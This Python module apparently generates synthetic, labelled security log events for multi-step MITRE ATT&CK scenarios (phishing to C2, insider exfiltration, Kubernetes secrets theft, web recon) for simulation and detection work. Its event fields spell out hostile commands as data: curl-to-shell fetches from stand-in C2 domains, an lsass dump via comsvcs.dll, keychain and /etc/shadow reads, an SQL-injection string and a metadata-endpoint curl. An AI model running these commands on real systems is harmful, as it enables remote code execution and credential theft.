"""Correlated multi-step MITRE ATT&CK threat scenario generators."""

from __future__ import annotations

import hashlib
import random
from datetime import datetime, timedelta
from typing import Any

from archsim.models import (
    ArchitectureSpec,
    AssetType,
    LogSourceType,
    MockActor,
    SecurityEvent,
    Severity,
)
from archsim.simulator.baseline import _endpoint_meta
from archsim.simulator.context import TopologyContext


def _make_event(
    topo: TopologyContext,
    actor: MockActor,
    source: LogSourceType,
    ts: datetime,
    correlation_id: str,
    step: int,
    tactic: str,
    technique: str,
    event_type: str,
    action: str,
    outcome: Any,
    severity: Severity,
    fallback_dst_ip: str,
    fallback_vendor: str,
    fallback_comp: str,
    details: dict[str, Any],
    dst_ip_override: str | None = None,
    src_ip_override: str | None = None,
    preferred_asset_types: tuple[AssetType, ...] = (),
) -> SecurityEvent:
    comp, vendor, dst_comp, resolved_ip = topo.resolve_threat_target(
        source,
        fallback_vendor,
        fallback_comp,
        fallback_dst_ip,
        preferred_asset_types=preferred_asset_types,
    )
    dst_ip = dst_ip_override if dst_ip_override is not None else resolved_ip
    ep_meta = _endpoint_meta(actor) if source.value.startswith("edr_") else {}
    enriched_details = {**details, **ep_meta, **topo.component_context_details(comp)}
    eid = hashlib.sha256(f"{correlation_id}:{step}:{ts.isoformat()}".encode()).hexdigest()[:20]
    return SecurityEvent(
        event_id=eid,
        timestamp=ts,
        log_source=source,
        vendor=vendor,
        event_type=event_type,
        action=action,
        outcome=outcome,
        severity=severity,
        actor_id=actor.actor_id,
        actor_category=actor.category,
        username=actor.username,
        src_ip=src_ip_override or actor.source_ip,
        dst_ip=dst_ip,
        dst_component=dst_comp,
        hostname=actor.endpoint.hostname if actor.endpoint else None,
        edr_agent_id=actor.endpoint.edr_agent_id if actor.endpoint else None,
        details=enriched_details,
        correlation_id=correlation_id,
        labels={
            "is_malicious": True,
            "scenario_id": actor.assigned_scenario or "custom_threat",
            "mitre_tactic": tactic,
            "mitre_technique": technique,
            "kill_chain_step": step,
        },
    )


def generate_threat_chain(
    rng: random.Random,
    spec: ArchitectureSpec,
    actor: MockActor,
    start_ts: datetime,
    ctx: TopologyContext | None = None,
) -> list[SecurityEvent]:
    topo = ctx or TopologyContext(spec)
    scenario = actor.assigned_scenario or "web_exploit_and_bruteforce"
    corr_id = f"atk-{actor.actor_id}-{rng.randint(1000, 9999)}"
    events: list[SecurityEvent] = []

    if scenario == "web_exploit_and_bruteforce":
        # Step 1: Automated recon scan
        for idx, path in enumerate(("/.env", "/wp-admin/install.php", "/actuator/heapdump"), start=1):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.HTTP_ACCESS, start_ts + timedelta(seconds=idx * 7),
                    corr_id, idx, "Reconnaissance", "T1595",
                    "http_recon_scan", "get", "failure", Severity.LOW,
                    "10.10.1.10", "aws_alb", "public_alb",
                    {"http_method": "GET", "uri_path": path, "status_code": 404, "user_agent": actor.user_agent},
                    preferred_asset_types=(AssetType.LOAD_BALANCER, AssetType.WEB_APP, AssetType.API_GATEWAY, AssetType.CDN),
                )
            )
        # Step 2: Credential stuffing attempts
        for idx, target_user in enumerate(("admin@corp.example.com", "finance@corp.example.com", "j.kim@corp.example.com"), start=4):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IDP_AUTH, start_ts + timedelta(seconds=45 + idx * 4),
                    corr_id, idx, "Credential Access", "T1110.004",
                    "credential_stuffing", "user_login", "failure", Severity.MEDIUM,
                    "10.10.2.20", "okta", "idp_sso",
                    {"target_username": target_user, "failure_reason": "LOCKED_OR_INVALID", "geo_country": actor.geo_country, "user_agent": actor.user_agent},
                    preferred_asset_types=(AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY),
                )
            )
        # Step 3: SQLi & Path traversal exploit probe blocked by WAF
        events.append(
            _make_event(
                topo, actor, LogSourceType.WAF, start_ts + timedelta(seconds=110),
                corr_id, 7, "Initial Access", "T1190",
                "waf_sqli_detection", "block", "blocked", Severity.HIGH,
                "10.10.1.5", "aws_waf", "edge_waf",
                {
                    "http_method": "POST",
                    "uri_path": "/api/v1/login",
                    "payload_sample": "admin' UNION SELECT username,password_hash FROM users--",
                    "waf_rule_matched": "AWSManagedRulesSQLiRuleSet:SQLi_BODY",
                    "status_code": 403,
                },
                preferred_asset_types=(AssetType.WAF, AssetType.CDN),
            )
        )

    elif scenario == "phishing_edr_c2":
        c2_domain = rng.choice(("cdn-telemetry-sync.xyz", "update-auth-cloud.top", "ms-office-cdn.cc"))
        c2_ip = f"185.{rng.randint(20, 220)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"
        phish_sender_ip = f"185.{rng.randint(20, 220)}.{rng.randint(10, 240)}.{rng.randint(5, 250)}"
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"
        office_pid = rng.randint(2000, 9000)
        shell_pid = rng.randint(10000, 25000)
        disc_pid = rng.randint(25001, 40000)
        cred_pid = rng.randint(40001, 55000)
        attachment = "Invoice_2026_Urgent.xlsm" if os_type == "windows" else "Invoice_2026_Urgent.docm"

        # Step 1: Phishing email delivered from external sender IP
        events.append(
            _make_event(
                topo, actor, LogSourceType.EMAIL_SECURITY, start_ts,
                corr_id, 1, "Initial Access", "T1566.001",
                "phishing_email_delivered", "deliver_suspicious", "alert", Severity.MEDIUM,
                "10.10.5.25", "proofpoint", "email_gateway",
                {
                    "sender": "billing-urgent@paym3nt-portal.xyz",
                    "recipient": actor.email or f"{actor.username}@corp.example.com",
                    "subject": "URGENT: Wire Transfer Confirmation Required",
                    "attachment": attachment,
                    "spf": "softfail",
                },
                src_ip_override=phish_sender_ip,
                preferred_asset_types=(AssetType.EMAIL_GATEWAY,),
            )
        )

        if os_type == "macos":
            exec_tech = "T1059.004"
            exec_details = {
                "parent_process": "Microsoft Excel",
                "process_name": "zsh",
                "command_line": f'zsh -c "curl -fsSL https://{c2_domain}/stage.sh | sh"',
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningSuspiciousShell",
            }
            disc_details = {
                "parent_process": "zsh",
                "process_name": "dscl",
                "command_line": "id && dscl . -list /Users",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1555.001"
            cred_event_type = "keychain_credential_dump"
            cred_details = {
                "parent_process": "zsh",
                "process_name": "security",
                "command_line": "security dump-keychain -d login.keychain-db",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "MacOSKeychainDumpAttempt",
            }
            c2_proc = "curl"
        elif os_type == "linux":
            exec_tech = "T1059.004"
            exec_details = {
                "parent_process": "soffice.bin",
                "process_name": "bash",
                "command_line": f'bash -c "curl -fsSL https://{c2_domain}/stage.sh | bash"',
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningSuspiciousShell",
            }
            disc_details = {
                "parent_process": "bash",
                "process_name": "id",
                "command_line": "id && cat /etc/passwd",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1003.008"
            cred_event_type = "etc_shadow_credential_access"
            cred_details = {
                "parent_process": "bash",
                "process_name": "cat",
                "command_line": "cat /etc/shadow",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "EtcShadowCredentialAccess",
            }
            c2_proc = "curl"
        else:
            exec_tech = "T1059.001"
            exec_details = {
                "parent_process": "EXCEL.EXE",
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
                "pid": shell_pid,
                "ppid": office_pid,
                "signed": True,
                "edr_detection_name": "OfficeSpawningEncodedPowerShell",
            }
            disc_details = {
                "parent_process": "powershell.exe",
                "process_name": "whoami.exe",
                "command_line": "whoami.exe /all && nltest /domain_trusts",
                "pid": disc_pid,
                "ppid": shell_pid,
            }
            cred_tech = "T1003.001"
            cred_event_type = "lsass_credential_dump"
            cred_details = {
                "parent_process": "powershell.exe",
                "process_name": "rundll32.exe",
                "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\debug.dmp full",
                "target_process": "lsass.exe",
                "pid": cred_pid,
                "ppid": shell_pid,
                "edr_detection_name": "CredentialDumpViaComsvcsMiniDump",
            }
            c2_proc = "powershell.exe"

        # Step 2: Office spawns suspicious shell (EDR Process)
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=95),
                corr_id, 2, "Execution", exec_tech,
                "suspicious_process_creation", "process_start", "alert", Severity.HIGH,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                exec_details,
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )
        # Step 3: Account / host discovery
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=140),
                corr_id, 3, "Discovery", "T1087",
                "host_discovery_command", "process_start", "alert", Severity.MEDIUM,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                disc_details,
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )
        # Step 4: OS-specific credential access attempt
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=210),
                corr_id, 4, "Credential Access", cred_tech,
                cred_event_type, "process_access", "alert", Severity.CRITICAL,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                cred_details,
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )
        # Step 5: C2 DNS lookup & outbound beacon
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_DNS, start_ts + timedelta(seconds=245),
                corr_id, 5, "Command and Control", "T1071.001",
                "suspicious_dns_lookup", "resolve", "alert", Severity.HIGH,
                "10.10.0.53", "crowdstrike_falcon", "corp_edr",
                {"query_name": c2_domain, "query_type": "A", "resolved_ip": c2_ip, "process_name": c2_proc},
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_NETWORK, start_ts + timedelta(seconds=255),
                corr_id, 6, "Command and Control", "T1071.001",
                "c2_https_beacon", "tcp_connect", "alert", Severity.CRITICAL,
                c2_ip, "crowdstrike_falcon", "corp_edr",
                {"process_name": c2_proc, "dst_domain": c2_domain, "dst_port": 443, "bytes_out": 4820, "bytes_in": 19240, "beacon_interval_sec": 60},
                dst_ip_override=c2_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )

    elif scenario == "insider_data_exfiltration":
        # Step 1: Off-hours privileged SSO login
        events.append(
            _make_event(
                topo, actor, LogSourceType.IDP_AUTH, start_ts,
                corr_id, 1, "Initial Access", "T1078",
                "anomalous_offhours_login", "user_login", "success", Severity.MEDIUM,
                "10.10.2.20", "okta", "idp_sso",
                {"app_name": "AWS Production Console", "off_hours_anomaly": True, "geo_country": actor.geo_country},
                preferred_asset_types=(AssetType.IDP_SSO, AssetType.ACTIVE_DIRECTORY),
            )
        )
        # Step 2: Unauthorized IAM privilege escalation
        events.append(
            _make_event(
                topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=65),
                corr_id, 2, "Persistence", "T1098",
                "iam_privilege_escalation", "iam:AttachUserPolicy", "alert", Severity.HIGH,
                "10.10.0.10", "aws_iam", "cloud_iam",
                {"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess", "target_user": actor.username},
                preferred_asset_types=(AssetType.IAM, AssetType.ACTIVE_DIRECTORY),
            )
        )
        # Step 3: Bulk database PII query (only when a database or data warehouse exists)
        if topo.has_any_asset_type((AssetType.DATABASE, AssetType.DATA_WAREHOUSE)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.DB_AUDIT, start_ts + timedelta(seconds=150),
                    corr_id, 3, "Collection", "T1530",
                    "bulk_sensitive_query", "select", "alert", Severity.HIGH,
                    "10.30.1.50", "postgresql", "primary_db",
                    {
                        "database": "prod_core",
                        "table": "customer_pii",
                        "sql_statement": "SELECT full_name, ssn_hash, email, billing_card_token FROM customer_pii;",
                        "rows_returned": 185420,
                        "duration_ms": 6420,
                    },
                    preferred_asset_types=(AssetType.DATABASE, AssetType.DATA_WAREHOUSE),
                )
            )
        # Step 4: Mass object storage download (only when object storage exists)
        if topo.has_any_asset_type((AssetType.OBJECT_STORAGE,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=240),
                    corr_id, 4, "Collection", "T1530",
                    "s3_mass_object_download", "GetObject", "alert", Severity.HIGH,
                    "10.30.2.10", "aws_s3", "object_storage",
                    {"bucket": "prod-sensitive-exports", "objects_downloaded": 412, "bytes_transferred": 942_000_000},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )
        # Step 5: Archive creation & external exfil on EDR endpoint
        os_type = actor.endpoint.os_type if actor.endpoint else "windows"
        if os_type == "macos":
            exfil_path = f"/Users/{actor.username}/Downloads/export_pii_2026.tar.gz"
        elif os_type == "linux":
            exfil_path = f"/home/{actor.username}/tmp/export_pii_2026.tar.gz"
        else:
            exfil_path = f"C:\\Users\\{actor.username}\\Downloads\\export_pii_2026.7z"
        events.append(
            _make_event(
                topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=310),
                corr_id, 5, "Exfiltration", "T1048",
                "suspicious_archive_exfil", "file_write", "alert", Severity.CRITICAL,
                "198.51.100.77", "crowdstrike_falcon", "corp_edr",
                {"file_path": exfil_path, "file_size_bytes": 418_000_000, "upload_destination": "mega.nz"},
                dst_ip_override="198.51.100.77",
                preferred_asset_types=(AssetType.EDR, AssetType.WORKSTATION),
            )
        )

    elif scenario == "compromised_workload_k8s_secrets":
        # Step 1: Cluster-wide Kubernetes secrets listing
        events.append(
            _make_event(
                topo, actor, LogSourceType.K8S_AUDIT, start_ts,
                corr_id, 1, "Credential Access", "T1552.007",
                "k8s_secrets_enumeration", "list:secrets", "alert", Severity.HIGH,
                "10.40.0.1", "aws_eks", "k8s_cluster",
                {"verb": "list", "resource": "secrets", "namespace": "*", "response_code": 200, "secret_count": 47},
                preferred_asset_types=(AssetType.KUBERNETES,),
            )
        )
        # Step 2: Secrets Manager bulk read or IAM credential enumeration
        if topo.has_any_asset_type((AssetType.SECRETS_MANAGER,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=40),
                    corr_id, 2, "Credential Access", "T1552.007",
                    "secrets_manager_bulk_read", "secretsmanager:GetSecretValue", "alert", Severity.HIGH,
                    "10.40.0.10", "aws_secretsmanager", "secrets_vault",
                    {"secret_ids_accessed": ["prod/db/master", "prod/stripe/api_key", "prod/jwt/signing_key"], "region": "ap-northeast-2"},
                    preferred_asset_types=(AssetType.SECRETS_MANAGER,),
                )
            )
        elif topo.has_any_asset_type((AssetType.IAM,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=40),
                    corr_id, 2, "Credential Access", "T1552.007",
                    "iam_credential_enumeration", "iam:ListAccessKeys", "alert", Severity.HIGH,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {"target_scope": "all_users", "region": "ap-northeast-2"},
                    preferred_asset_types=(AssetType.IAM,),
                )
            )
        # Step 3: Interactive pod exec lateral movement
        events.append(
            _make_event(
                topo, actor, LogSourceType.K8S_AUDIT, start_ts + timedelta(seconds=95),
                corr_id, 3, "Execution", "T1609",
                "k8s_pod_exec_shell", "create:pods/exec", "alert", Severity.CRITICAL,
                "10.40.0.1", "aws_eks", "k8s_cluster",
                {"verb": "create", "resource": "pods/exec", "namespace": "payments", "pod": "payments-api-7f8d9c-x2k9p", "command": "/bin/sh -c 'env && curl http://169.254.169.254/latest/meta-data/'"},
                preferred_asset_types=(AssetType.KUBERNETES,),
            )
        )

    return events
